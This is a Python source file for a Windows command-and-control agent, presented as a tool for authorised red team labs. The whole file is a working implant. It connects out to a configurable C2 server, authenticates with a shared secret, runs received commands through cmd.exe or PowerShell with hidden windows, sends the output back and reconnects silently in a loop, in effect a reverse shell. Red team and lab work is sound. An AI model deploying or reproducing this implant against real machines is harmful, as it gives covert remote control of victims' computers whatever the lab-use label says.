# c2_agent.py
# Lightweight C2 agent for authorized Red Team lab use only.
# Python 3.8+ | Windows | stdlib only
# Limited to cmd.exe /c and powershell.exe -Command

import socket
import subprocess
import hashlib
import time
import sys
import os

# ============== CONFIG ==============
SERVER = "127.0.0.1"      # C2 server IP
PORT = 4444               # C2 server port
SECRET = "lab-secret-change-me"   # must match server
RECONNECT_DELAY = 5       # seconds between reconnect attempts
BUFFER = 4096
# ====================================

def token_hash(secret: str) -> str:
    return hashlib.sha256(secret.encode()).hexdigest()

def run_cmd(command: str) -> str:
    """Execute via cmd.exe /c and return combined stdout+stderr."""
    try:
        proc = subprocess.run(
            ["cmd.exe", "/c", command],
            capture_output=True,
            text=True,
            timeout=60,
            creationflags=subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0
        )
        out = (proc.stdout or "") + (proc.stderr or "")
        return out if out else "(no output)\n"
    except subprocess.TimeoutExpired:
        return "[timeout after 60s]\n"
    except Exception as e:
        return f"[error] {e}\n"

def run_ps(command: str) -> str:
    """Execute via powershell.exe -Command and return combined stdout+stderr."""
    try:
        proc = subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", command],
            capture_output=True,
            text=True,
            timeout=60,
            creationflags=subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0
        )
        out = (proc.stdout or "") + (proc.stderr or "")
        return out if out else "(no output)\n"
    except subprocess.TimeoutExpired:
        return "[timeout after 60s]\n"
    except Exception as e:
        return f"[error] {e}\n"

def connect_and_serve():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    sock.connect((SERVER, PORT))

    # handshake
    sock.sendall((token_hash(SECRET) + "\n").encode())
    resp = sock.recv(BUFFER).decode(errors="ignore").strip()
    if resp != "OK":
        sock.close()
        raise ConnectionError("Auth failed")

    sock.settimeout(None)
    while True:
        data = sock.recv(BUFFER)
        if not data:
            raise ConnectionError("Server closed")
        line = data.decode(errors="ignore").strip()
        if not line:
            continue
        if line.upper() == "EXIT":
            break

        if line.startswith("cmd "):
            result = run_cmd(line[4:])
        elif line.startswith("ps "):
            result = run_ps(line[3:])
        else:
            result = "[invalid prefix — use cmd or ps]\n"

        # send result + end marker
        payload = (result + "<<<END>>>").encode()
        sock.sendall(payload)

    sock.close()

def main():
    while True:
        try:
            connect_and_serve()
        except (ConnectionRefusedError, ConnectionError, OSError, socket.timeout):
            pass  # silent reconnect
        except KeyboardInterrupt:
            break
        time.sleep(RECONNECT_DELAY)

if __name__ == "__main__":
    main()
